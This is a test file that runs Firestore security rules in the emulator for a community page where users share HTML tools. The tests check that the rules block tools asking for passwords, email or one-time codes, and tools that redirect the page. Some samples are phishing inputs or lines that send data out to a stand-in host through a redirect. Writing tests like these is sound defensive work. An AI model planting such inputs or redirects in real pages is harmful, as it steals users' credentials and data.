// Firestore security rules for the community, run against the Firestore emulator:
//   npm run test:rules
import { deleteApp, initializeApp, type FirebaseApp } from "firebase/app";
import { connectFirestoreEmulator, doc, getFirestore, setDoc } from "firebase/firestore";
import { afterAll, describe, expect, it } from "vitest";

const host = (process.env.FIRESTORE_EMULATOR_HOST ?? "127.0.0.1:8080").split(":");
const apps: FirebaseApp[] = [];

function dbAs(uid: string) {
  const app = initializeApp({ projectId: "demo-practice-lab", apiKey: "fake" }, `as-${uid}-${apps.length}`);
  apps.push(app);
  const db = getFirestore(app);
  connectFirestoreEmulator(db, host[0]!, Number(host[1]), { mockUserToken: { user_id: uid, sub: uid } });
  return db;
}

afterAll(async () => {
  await Promise.all(apps.map((app) => deleteApp(app)));
});

function entry(uid: string, html: string) {
  return {
    id: `${uid}-t1`,
    ownerId: uid,
    ownerName: "Ann",
    toolId: "t1",
    version: 1,
    title: "Metronome",
    description: "A click",
    category: "rhythm",
    tool: { manifest: { title: "Metronome" }, html },
    publishedAt: 1,
    updatedAt: 1,
  };
}

async function publish(html: string) {
  const uid = "alice";
  const db = dbAs(uid);
  return setDoc(doc(db, "community", `${uid}-t1`), entry(uid, html)).then(() => "allowed", () => "denied");
}

describe("community rules", () => {
  it("lets a publisher publish an ordinary tool", async () => {
    expect(await publish(`<input type="number"><script>lab.clock.start(); const here = location.hash; if (location.href === "x") {}</script>`)).toBe("allowed");
  });

  it("refuses tools that ask for passwords, email or codes", async () => {
    for (const html of [`<input type="password">`, `<INPUT type=email>`, `<input autocomplete="one-time-code">`, `<p>x</p>\n<input\n type = 'tel'>`]) {
      expect(await publish(html), html).toBe("denied");
    }
  });

  it("refuses tools that change their page's address", async () => {
    for (const html of [
      `<script>location.href = "https://example.com/?" + d;</script>`,
      `<script>\nwindow.location = u;</script>`,
      `<script>location.assign(u)</script>`,
      `<meta http-equiv="refresh" content="0;url=https://example.com">`,
      `<base href="https://example.com/">`,
    ]) {
      expect(await publish(html), html).toBe("denied");
    }
  });

  it("handles a tool at the size limit", async () => {
    expect(await publish(`<p>${"a".repeat(250_000)}</p>`)).toBe("allowed");
    expect(await publish(`<p>${"a".repeat(250_000)}</p><input type="password">`)).toBe("denied");
  });
});
